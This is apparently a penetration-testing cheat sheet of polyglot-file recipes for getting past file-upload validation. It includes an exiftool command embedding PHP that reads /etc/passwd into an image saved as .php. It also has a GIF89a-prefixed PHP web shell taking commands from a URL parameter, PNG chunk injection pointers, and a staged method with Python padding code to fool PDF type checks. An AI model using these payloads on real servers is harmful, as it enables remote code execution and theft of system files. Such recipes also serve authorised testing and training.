# Polyglot construction recipes

## EXIF metadata polyglot (ExifTool)

Works when the server validates that the upload *is* a genuine image (magic bytes, dimensions)
but doesn't strip metadata:

```bash
# 1. Inject the payload into a real image's Comment field, save with an executable extension
exiftool -Comment="<?php echo file_get_contents('/etc/passwd'); ?>" image.jpg -o polyglot.php

# 2. Verify the payload actually landed
exiftool polyglot.php   # should show Comment: <?php ...

# 3. Upload polyglot.php as the avatar/attachment/etc.
# 4. Get the stored path from the upload response (check Burp proxy history if not returned directly)
# 5. Request the file directly and look for your PHP output inside the binary image data
```

If `Comment` gets stripped specifically, try other EXIF fields: `Artist`, `Copyright`,
`Description`, `Title`.

If the server re-saves/recompresses the image (thumbnailing, optimization), EXIF-based polyglots
get wiped — move to the chunk-based technique below instead.

## Magic-byte forging (signature-only checks)

Prepend the magic bytes of an allowed format directly before the payload — works when the check
only reads the first few bytes and never parses the rest:

```
GIF89a;<?php system($_GET['cmd']); ?>
```

## PNG chunk-based injection (survives recompression)

When the server actually reprocesses the image (resize/recompress/thumbnail), metadata-based
tricks above get stripped because the pixel data is re-encoded from scratch — but certain PNG
chunk types can survive specific processing libraries:

- **IDAT chunk** — survives libraries that copy raw pixel data through without full re-encoding
- **PLTE chunk** — targets palette-based processing paths (e.g. `imagecopyresized`-style resizing)
- **tEXt chunk** — targets thumbnail generators that preserve text chunks (e.g. some
  `thumbnailImage` implementations)

These require purpose-built tooling to construct correctly (the payload has to survive the PNG
chunk CRC and the specific library's parsing path) — search for chunk-injection tools/scripts on
GitHub matched to the specific library/version in use on the target, rather than hand-crafting
the chunk bytes.

## JSON-as-PDF (or similar structured-format) bypass

Useful pattern whenever an endpoint validates "is this really a PDF" (or any structured format)
before accepting a JSON/text payload wrapped around it. Fingerprint the validation library first:

1. Upload plain JSON. "Not a valid PDF" (or similar) ⇒ content is actually inspected.
2. Upload a file starting with `%PDF` on the first line, JSON everywhere else. Accepted ⇒ the
   check is a simple header-string sniff (e.g. libraries like `mmmagic`).
3. Upload a file with a full minimal PDF *structure* embedded as a JSON field value. Accepted ⇒
   the check parses PDF structure more deeply (e.g. `pdflib`-style).
4. Upload a file over ~1MB with a PDF header at the very start. Accepted ⇒ the check is a
   generic file-type binary sniff (e.g. `file`/libmagic) that only looks at the leading bytes
   regardless of what follows.

Once you know which case applies:

```
# Case 2 — header-string sniff: just prepend before your JSON
%PDF-1.4
{"payload": "your data here"}
```

```
# Case 3 — structural check: embed a minimal PDF object structure as a field value
"%PDF-1.4\n1 0 obj\n<</Type /Catalog>>\nendobj\nxref\n%%EOF"
```

```python
# Case 4 — generic binary sniff: pad past the sniff window with a real PDF header first
with open('bypass.json', 'w') as f:
    f.write('%PDF-1.4\n1 0 obj\n<</Type /Catalog>>\nendobj\n%%EOF\n')
    f.write('A' * 1100000)
    f.write('{"payload": "your data here"}')
```

Apply the same staged-fingerprinting logic to any other structured format the target validates
(office documents, archives, etc.) — identify what's actually checked before guessing at a bypass.
